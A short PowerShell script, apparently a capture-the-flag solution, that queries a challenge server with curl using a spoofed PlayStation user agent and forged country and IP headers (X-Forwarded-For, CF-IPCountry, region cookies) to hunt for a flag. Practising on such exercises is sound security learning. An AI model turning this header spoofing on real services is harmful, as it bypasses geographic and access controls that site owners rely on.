$U="http://challenge.tcshackquest.com:37714/";$UA="Mozilla/5.0 (PlayStation; PlayStation 5/2.26)"
$ipmap=@{KI="103.1.180.1";NZ="203.97.0.1"}
foreach($c in @("KI","NZ")){
 $ip=$ipmap[$c]
 $h=@("-H","CF-IPCountry: $c","-H","X-AppEngine-Country: $c","-H","X-Country: $c","-H","X-Geo-Country: $c","-H","X-Forwarded-For: $ip","-H","X-Real-IP: $ip","-H","Accept-Language: en-$c","-H","Cookie: region=$c; country=$c; store=$c")
 $r=(curl.exe -s -A "$UA" @h $U) -join "`n"
 if($r -match 'HQ11\{[^}]+\}'){"FLAG!! $c -> "+$Matches[0];break}
 else{$f=[regex]::Matches($r,'class="ch"[^>]*>(.)</span>')|%{$_.Groups[1].Value};"$c footer="+(-join $f)}
}